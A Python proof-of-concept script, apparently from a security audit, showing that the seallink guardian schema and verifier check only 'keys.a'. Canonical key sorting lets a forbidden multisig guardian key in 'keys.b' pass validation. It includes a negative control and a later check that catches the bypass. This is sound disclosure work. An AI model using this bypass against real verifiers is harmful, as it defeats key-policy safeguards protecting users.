#!/usr/bin/env python3
"""PoC for H-31 [MEDIUM-HIGH — Class I (Wire/Schema & Step 9b.1/9b.6 bypass) + Class II (clean-room origin_status divergence)]:
schemas/guardian.schema.json (L138-144) and tools/seallink_verifier.py Step 9b.1 (L3010-3016)
attempt to enforce H-S3-20 (single CompressedPubkey66 guardian_seal_pk) by constraining ONLY
`active_policy.keys.a` to CompressedPubkey66 — erroneously assuming `keys.a` is always
guardian_seal_pk!

Because canonical_branch_pair sorts by canonical JCS bytes where `"` (0x22) < `{` (0x7B),
whenever `disposer_pk` is a single CompressedPubkey66 string and `guardian_seal_pk` is a
forbidden BranchKeySpec multisig object (2-of-2 or 2-of-3), canonical ordering ALWAYS places:
  - `keys.a = disposer_pk` (CompressedPubkey66 string -> PASSES schema & Step 9b.1!)
  - `keys.b = guardian_multisig` (BranchKeySpec -> PASSES schema & Step 9b.6 L2561!)

Empirical proofs on unmodified tools/seallink_verifier.py:
  1. Positive Class-I Exploit (Wire / Schema / Step 9b.1 / Step 9b.6):
     Both 2-of-2 and 2-of-3 multisig guardian_seal_pk in `0x12` seallink-guardian/1 PASS
     strict Draft 2020-12 `schemas/guardian.schema.json` AND full `_verify_object_wire`!
  2. Negative control: Putting multisig in `keys.a` fails Step 8/9b.1 WIRE_MEMBER.
  3. Class-II clean-room divergence check: Inside `verify_origin_and_status`, tools/ L9891-9894
     defends by checking `isinstance(other_k_12, str)` -> `contested_burned`, whereas any
     clean-room impl trusting schemas/guardian.schema.json L144's comment admits multisig!

Spec/Schema citations:
  - schemas/guardian.schema.json (L124-145)
  - spec/SPEC-04-origin-and-guardianship.md §3.2 (L90, L94)
  - spec/SPEC-02-ledger-and-names.md §3.1 (L81, L97)
Impl citations:
  - tools/seallink_verifier.py L3010-3016 (Step 9b.1 bug), L9890-9894 (trace_slot defense)
  - tools/seallink_ref.py L2559-2562 (only forbids 2-of-2 on branch a)
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "300602010102010101"


def kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h31:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def h32(label: str) -> str:
    return sl.sha256(f"poc-h31:{label}".encode("utf-8")).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = kp("funder")
    ftx = h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": ftx,
        "_fund_k": fk,
    }


def w_in(ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [w_in(ch)],
        "outputs": outs,
    }


def add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any], *, first_h: int, upd_h: int) -> dict[str, Any]:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert sv.jsonschema_available() is True, "strict Draft 2020-12 jsonschema must be enabled"
    ch = make_chain(tip_h=750000)
    ki_o, ki_cred = kp("iss-o"), kp("iss-cred")
    kw_o, kg1_o, kg1_gr = kp("ward-o"), kp("g1-o"), kp("g1-gr")
    kd, ka, kc, k_bs, k_ss = kp("disp"), kp("arb"), kp("chal"), kp("bseal"), kp("sseal")
    km1, km2, km3 = kp("ms1"), kp("ms2"), kp("ms3")

    iss_reg = {"txid": h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name(ch, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, first_h=748000, upd_h=748100)

    g1_reg = {"txid": h32("g1-fu"), "vout": 0}
    g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": g1_reg}
    add_name(ch, "id/g1", g1_reg, kg1_o["owner_pol"], {"link": {"grant": kg1_gr["xonly"]}}, first_h=748000, upd_h=748100)

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()

    bseal_tx, sseal_tx, ros_tx, vac_tx, rseal_tx = h32("bseal"), h32("sseal"), h32("ros"), h32("vac"), h32("rseal")
    add_tx(ch, bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, ros_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch, vac_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch, rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    disc_salt = h32("g1-disc")
    q_one = {"den": 1, "min": 1, "num": 1}
    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/ward1", "intended_owner_policy": kw_o["owner_pol"]},
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 144,
            "arbiter_pk": ka["pk33"],
            "challenger_pk": kc["pk33"],
            "disposer_pk": kd["pk33"],
            "quorums": {"contract_assent": q_one, "custody_change": q_one, "effect_grant": q_one, "routine_read": q_one},
            "revision": 1,
            "revision_size": 1,
            "roster_seal": {"script_policy": vac_pol, "txid": ros_tx, "vout": 0},
            "slots": [{"initial_guardian_commitment": sl.clause_commit(disc_salt, g1_pin), "slot": 1, "vacant_utxo": {"txid": vac_tx, "vout": 0}}],
        },
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "agent",
        "request_sha256": h32("req-w"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": kw_o["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = h32("orig-atx")
    add_tx(ch, orig_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    w_reg = {"txid": h32("w-fu"), "vout": 0}
    w_bnd = {
        "binding_mode": "initial", "genesis": GENESIS, "name": "id/ward1", "network": "main",
        "origin_id": oid, "owner_policy": kw_o["owner_pol"], "registration": w_reg, "seq": 1,
        "type": "seallink-name-binding/1",
    }
    w_bind_tx = h32("w-bind")
    ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = w_bind_tx
    add_tx(ch, w_bind_tx, 748500, {}, inputs=[w_in(ch, bseal_tx, 0, key_info=k_bs)], opreturn_hex=sl.encode_opreturn(0x0c, sl.object_id(w_bnd), reg_txid_hex=w_reg["txid"], reg_vout=0).hex())
    add_name(ch, "id/ward1", w_reg, kw_o["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600)

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin], enabled_modules=sv.ALL_OPTIONAL_MODULES)

    # ------------------------------------------------------------------
    # POSITIVE EXPLOIT (Class I — Wire/Schema & Step 9b.1/9b.6 bypass):
    # Construct 0x12 seallink-guardian/1 with single disposer_pk (keys.a) and
    # forbidden multisig guardian_seal_pk (2-of-2 AND 2-of-3 in keys.b)!
    # ------------------------------------------------------------------
    msig_2of2 = {"m": 2, "pks": sorted([km1["pk33"], km2["pk33"]])}
    msig_2of3 = {"m": 2, "pks": sorted([km1["pk33"], km2["pk33"], km3["pk33"]])}
    built_envs: dict[str, dict[str, Any]] = {}
    for label, g_msig in (("2-of-2", msig_2of2), ("2-of-3", msig_2of3)):
        pair = sl.canonical_branch_pair(kd["pk33"], g_msig)
        assert pair["a"] == kd["pk33"] and pair["b"] == g_msig, f"Canonical sort puts single key in a, multisig in b: {pair}"
        ap_pol = {"kind": "branch", "template": "either_of_2", "keys": pair}
        g_rec_p = {
            "activation_mode": "initial",
            "active_policy": ap_pol,
            "active_vout": 1,
            "genesis": GENESIS,
            "guardian": g1_pin,
            "issuer": iss_role_pin,
            "network": "main",
            "origin_id": oid,
            "prev_outpoint": {"txid": vac_tx, "vout": 0},
            "revision": 1,
            "slot": 1,
            "term": {"mode": "indefinite"},
            "type": "seallink-guardian/1",
        }
        g_rec_env = sl.sign_envelope(g_rec_p, [ki_cred["sk"]])
        built_envs[label] = g_rec_env
        # Step 8 closed Draft 2020-12 schema check PASSES!
        sch_err = sv.validate_against_schema("schemas/guardian.schema.json", g_rec_env, require_jsonschema=True)
        assert sch_err is None, f"Unexpected schema refusal for {label}: {sch_err}"
        # Full wire pipeline (Steps 1..10, incl. Step 9b.1 L3010-3016 & Step 9b.6 L2561) PASSES!
        ok_w, res_w = v._verify_object_wire(g_rec_env, expected_type="seallink-guardian/1")
        assert ok_w is True, f"Expected wire bypass for {label}, got {(ok_w, res_w)}"
        print(f"PASS [Class-I wire/schema exploit {label}]: 0x12 GuardianRecord with forbidden {label} multisig guardian_seal_pk in keys.b PASSES schemas/guardian.schema.json + Step 9b.1 + Step 9b.6!")

    # ------------------------------------------------------------------
    # NEGATIVE CONTROL: Putting multisig in keys.a (invalid schema & Step 9b.1)
    # IS rejected as WIRE_MEMBER!
    # ------------------------------------------------------------------
    bad_g_p = copy.deepcopy(built_envs["2-of-3"]["payload"])
    bad_g_p["active_policy"]["keys"] = {"a": msig_2of3, "b": kd["pk33"]}
    bad_g_env = sl.sign_envelope(bad_g_p, [ki_cred["sk"]])
    ok_bad, code_bad = v._verify_object_wire(bad_g_env, expected_type="seallink-guardian/1")
    assert ok_bad is False and code_bad == "WIRE_MEMBER", (ok_bad, code_bad)
    print(f"PASS [negative-control]: Multisig placed in keys.a is rejected by schema/Step 9b.1 -> {code_bad}")

    # ------------------------------------------------------------------
    # CLASS-II CHECK: Inside verify_origin_and_status, tools/ L9891-9894 catches
    # the bypassed 0x12 multisig guardian_seal_pk and marks Slot 1 contested_burned,
    # whereas clean-room impls trusting schemas/guardian.schema.json L144 admit it!
    # ------------------------------------------------------------------
    g_env_2of3 = built_envs["2-of-3"]
    g_id_2of3 = sl.object_id(g_env_2of3["payload"])
    g1_as_p = {
        "expires_at": ch["block_times"]["748700"] + 3600, "genesis": GENESIS,
        "issued_at": ch["block_times"]["748700"] - 60, "network": "main",
        "nonce": h32("g1-in-as"), "party_id": "g1", "party_name": "id/g1",
        "party_role": "guardian", "target_id": g_id_2of3, "target_type": "seallink-guardian/1",
        "type": "seallink-assent/1",
    }
    g1_as_env = sl.sign_envelope(g1_as_p, [kg1_gr["sk"]])
    ga_anc_tx = h32("ga-anc")
    add_tx(ch, ga_anc_tx, 748700, {}, opreturn_hex=sl.encode_opreturn(0x01, sl.content_addr(g1_as_env)).hex())
    act_spk = sl.compile_script_policy(g_env_2of3["payload"]["active_policy"])[0].hex()
    act_tx = h32("act-2of3")
    ch["txs"][vac_tx]["outputs"]["0"]["spent_by_txid"] = act_tx
    add_tx(
        ch, act_tx, 748700,
        {"1": {"script_pubkey_hex": act_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": vac_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x12, sl.content_addr(g_env_2of3)).hex(),
    )
    ob = {
        "guardian_assent_anchors": {g_id_2of3: ga_anc_tx},
        "guardian_assents": [g1_as_env],
        "guardian_records": [g_env_2of3],
        "initial_guardian_disclosures": {"1": {"salt_hex": disc_salt}},
        "name_binding": w_bnd,
        "name_binding_txid": w_bind_tx,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
    }
    st, err = v.verify_origin_and_status(ob, clean_ch(ch))
    assert err is None and st is not None and st["slots"][1]["state"] == "contested_burned", (st, err)
    print("PASS [Class-II origin_status check]: tools/ L9891-9894 catches bypassed 0x12 multisig -> slots[1].state='contested_burned'")


if __name__ == "__main__":
    main()
